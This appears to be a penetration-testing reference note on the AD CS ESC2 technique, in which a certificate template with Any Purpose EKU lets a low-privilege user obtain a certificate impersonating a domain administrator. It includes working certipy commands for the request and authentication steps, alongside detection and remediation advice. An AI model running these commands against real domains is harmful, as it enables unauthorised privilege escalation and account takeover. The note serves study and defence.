---
note_id: AD-4C-05
title: "AD CS ESC2 (broad certificate purpose)"
type: technique
phase: privesc
mitre: [T1649]
impact_tier: standard
state_modifying: false
tools: [certipy, certify]
canvas_node_id: 87435f860815
tags: [active-directory, technique, phase/privesc, mitre/T1649]
---

# AD CS ESC2 (broad certificate purpose)

**MITRE:** `T1649`  |  **Phase:** `privesc`  |  **Tools:** `certipy`, `certify`
> **Detection:** Review template EKU/application-policy settings and correlate issuance with certificate authentication or other unexpected use.

---

### Affected object / attribute
**Certificate template** with **Any Purpose EKU** (`2.5.29.37.0`) or no EKU.

### Concept (deep)
The **Any Purpose EKU** satisfies any service authentication requirement. It is effectively equivalent to ESC1 for impersonation but does **not** require the Client Authentication EKU specifically. The attacker requests a certificate with an arbitrary SAN and authenticates as the target.

### Commands
```bash
# Same as ESC1 — the vulnerable template has Any Purpose EKU
certipy req -u lowpriv@corp.local -p 'Password123!' \
  -ca CORP-CA -template AnyPurposeTemplate \
  -upn administrator@corp.local
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.5
```

### Impact / detection
Same as ESC1. **Flag templates with Any Purpose EKU** and remove the EKU or restrict enrolment.

---

## Connections
- **Parent MOC:** [[04c - AD CS Exploitation Pipeline]]
- **Downstream / Next Steps:** [[ADCS ESC8 (NTLM relay to CA web enrollment)]] *(broad purpose / relay)*
- **Related Concepts:** [[ADCS ESC1]], [[AD CS ESC3 (enrollment-agent policy)]], [[AD CS ESC taxonomy overview]]
- **Tools Used:** [[Certipy]], [[Certify]]
- **Visual Map:** [[AD.canvas]]
